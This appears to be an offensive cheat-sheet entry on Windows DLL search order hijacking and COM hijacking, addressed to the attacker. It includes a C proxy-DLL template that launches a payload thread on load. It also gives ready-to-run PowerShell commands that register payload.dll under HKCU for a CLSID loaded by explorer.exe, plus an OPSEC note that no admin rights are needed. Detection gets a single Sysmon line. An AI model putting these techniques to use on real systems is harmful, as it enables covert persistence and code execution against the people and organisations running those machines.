# Windows: DLL Hijacking and COM Hijacking

### DLL Search Order Hijacking

When an application loads a DLL without specifying a full path, Windows
searches directories in a defined order. You place a malicious DLL in a
directory searched before the legitimate one.

Find hijackable DLLs with Process Monitor: filter on `Result = NAME NOT FOUND`
and `Path ends with .dll`. Applications loading DLLs without full paths search
the application directory before System32, so you place your DLL alongside the
binary.

```c
// Minimal proxy DLL template (forwards calls to legit DLL)
// Compile: cl /LD /Fe:target.dll hijack.c
#include <windows.h>
#pragma comment(linker, "/export:OriginalFunc=legit.OriginalFunc")

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Execute payload in a new thread
        CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)PayloadFunc, NULL, 0, NULL);
    }
    return TRUE;
}
```

### COM Hijacking

COM objects are resolved via registry. You insert your DLL into the lookup
chain by writing to HKCU, which takes precedence over HKLM entries.

```powershell
# Find COM objects scheduled to load (hijack candidates)
# Look for InprocServer32 keys under HKLM that do not exist under HKCU

# Hijack a COM object used by explorer.exe
# CLSID {BCDE0395-E52F-467C-8E3D-C4579291692E} -- MMDeviceEnumerator
New-Item -Path "HKCU:\Software\Classes\CLSID\{BCDE0395-E52F-467C-8E3D-C4579291692E}\InprocServer32" -Value "C:\Users\Public\payload.dll" -Force
New-ItemProperty -Path "HKCU:\Software\Classes\CLSID\{BCDE0395-E52F-467C-8E3D-C4579291692E}\InprocServer32" -Name "ThreadingModel" -Value "Both" -Force
```

OPSEC note: COM hijacking under HKCU requires no admin rights. The payload
loads whenever the COM object is instantiated. Sysmon event 7 (ImageLoad)
detects suspicious DLL loads.

---
